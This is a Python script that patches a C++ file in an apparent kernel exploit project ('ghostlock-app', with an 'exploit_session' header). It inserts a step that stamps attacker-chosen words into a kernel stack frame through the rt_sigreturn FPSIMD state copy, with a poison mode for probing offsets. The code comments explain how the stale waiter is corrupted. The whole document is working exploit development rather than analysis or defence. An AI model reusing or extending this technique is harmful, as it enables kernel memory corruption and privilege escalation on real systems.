p = r"ghostlock-app\src\core\route\select_stack_route.cpp"
s = open(p, encoding='utf-8', newline='').read()
nl = "\r\n" if "\r\n" in s else "\n"

inc = '#include "session/exploit_session.hpp"'
assert inc in s, "anchor include not found"
add = '#include "support/sigreturn_stamp.h"'
if add not in s:
    s = s.replace(inc, inc + nl + add, 1)

# now insert the stamping step
anchor = '            pr_info("pselect pre-select attempt=%d/%d compact=%d +%.0fms\\n",'
if "GLK_SIGRETURN" not in s:
    assert anchor in s, "pre-select log not found"
    new = nl.join([
        "            /* GLK_SIGRETURN stamps the stale waiter through rt_sigreturn's",
        "             * fpsimd copy instead of the fd_set window: the kernel copies",
        "             * 0x210 bytes of user_fpsimd_state into a stack local, so the",
        "             * payload no longer depends on fd_set geometry.  The offset",
        "             * between that local and the victim frame still has to be found,",
        "             * so GLK_SIGRETURN_POISON fills every word with a poison first:",
        "             * a fault inside raw_spin_trylock()/the chain proves the copy",
        "             * reaches the waiter at all. */",
        "            if (std::getenv(\"GLK_SIGRETURN\") != nullptr) {",
        "                static bool armed = false;",
        "                if (!armed) armed = support::sigreturn_stamp_arm();",
        "                uint64_t stamp_words[64] = {};",
        "                if (std::getenv(\"GLK_SIGRETURN_POISON\") != nullptr) {",
        "                    for (size_t i = 0; i < 64; i++) stamp_words[i] = 0xdead0000dead0000ULL;",
        "                } else {",
        "                    for (size_t i = 0; i < std::size(words) && i < 64; i++)",
        "                        stamp_words[i] = words[i].value;",
        "                }",
        "                const char *stamp_err = nullptr;",
        "                const int32_t stamp_rc =",
        "                        support::sigreturn_stamp(stamp_words, 64, &stamp_err);",
        "                pr_info(\"sigreturn stamp rc=%d err=%s\\n\", stamp_rc,",
        "                        stamp_err != nullptr ? stamp_err : \"ok\");",
        "            }",
        anchor,
    ])
    s = s.replace(anchor, new, 1)
else:
    print("step already present")
open(p, 'w', encoding='utf-8', newline='').write(s)
print("sigreturn include + step ready")
